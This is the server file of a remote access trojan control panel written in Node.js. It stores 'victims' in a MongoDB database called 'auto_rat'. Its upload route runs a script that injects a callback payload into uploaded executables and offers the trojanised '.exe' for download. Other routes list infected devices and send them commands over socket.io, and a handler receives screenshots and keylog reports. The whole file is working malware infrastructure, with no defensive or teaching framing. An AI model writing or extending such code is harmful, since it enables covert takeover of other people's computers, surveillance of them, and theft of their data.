// server.js
const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const mongoose = require('mongoose');
const multer = require('multer');
const { exec } = require('child_process');
const path = require('path');
const fs = require('fs');

const app = express();
const server = http.createServer(app);
const io = new Server(server, {
  cors: { origin: "*" } // Allow Netlify frontend
});

// MongoDB Connection
mongoose.connect(process.env.MONGO_URI || 'mongodb://localhost:27017/auto_rat', {
  useNewUrlParser: true,
  useUnifiedTopology: true
});

// Schema
const VictimSchema = new mongoose.Schema({
  socketId: String,
  name: String,
  os: String,
  ip: String,
  lastSeen: { type: Date, default: Date.now },
  status: { type: String, default: 'Active' },
  commands: [{ type: String }] // Pinned commands
});
const Victim = mongoose.model('Victim', VictimSchema);

// Multer Setup for Uploads
const storage = multer.diskStorage({
  destination: './uploads/',
  filename: (req, file, cb) => {
    cb(null, Date.now() + '-' + file.originalname);
  }
});
const upload = multer({ storage });

app.use(express.json());
app.use('/uploads', express.static('uploads'));

//Front & Backend Communication 
const cors = require('cors');
app.use(cors());

// Routes
app.post('/upload', upload.single('file'), async (req, res) => {
  if (!req.file) return res.status(400).send('No file uploaded');
  
  const payloadPath = path.join(__dirname, 'payloads', `${Date.now()}_injected.exe`);
  
  // Call Python script to inject payload
  exec(`python3 ${path.join(__dirname, 'inject_payload.py')} ${req.file.path} ${process.env.SOCKET_IO_URL || 'ws://localhost:3000'} ${payloadPath}`, (error, stdout, stderr) => {
    if (error) {
      console.error(`Injection error: ${error.message}`);
      return res.status(500).send('Injection failed');
    }
    res.json({ 
      message: 'Payload generated successfully', 
      downloadUrl: `/payloads/${path.basename(payloadPath)}` 
    });
  });
});

app.get('/victims', async (req, res) => {
  const victims = await Victim.find().sort({ lastSeen: -1 });
  res.json(victims);
});

app.post('/commands/:id', async (req, res) => {
  const { id } = req.params;
  const { command } = req.body;
  
  const victim = await Victim.findById(id);
  if (!victim) return res.status(404).send('Victim not found');

  // Add to pinned commands if requested (simplified logic)
  if (command === 'pin') {
     // Logic to pin specific command would go here based on frontend request
  }

  // Emit to specific client
  io.to(victim.socketId).emit('receive-command', command);
  res.json({ success: true });
});

// Socket.io Handling
io.on('connection', (socket) => {
  console.log('User connected:', socket.id);

  socket.on('register-victim', async (data) => {
    let victim = await Victim.findOne({ socketId: socket.id });
    if (!victim) {
      victim = new Victim({
        socketId: socket.id,
        name: data.name || 'Unknown Device',
        os: data.os || 'Unknown OS',
        ip: socket.handshake.address,
        lastSeen: new Date()
      });
      await victim.save();
    } else {
      victim.lastSeen = new Date();
      victim.status = 'Active';
      await victim.save();
    }
    
    socket.join(socket.id);
    io.emit('update-victims'); // Notify dashboard
  });

  socket.on('disconnect', async () => {
    const victim = await Victim.findOne({ socketId: socket.id });
    if (victim) {
      victim.status = 'Inactive';
      await victim.save();
      io.emit('update-victims');
    }
  });

  socket.on('victim-report', (data) => {
    console.log(`Report from ${socket.id}:`, data);
    // Handle screenshots, keylog data, etc.
  });
});

const PORT = process.env.PORT || 3000;
server.listen(PORT, () => console.log(`Server running on port ${PORT}`));
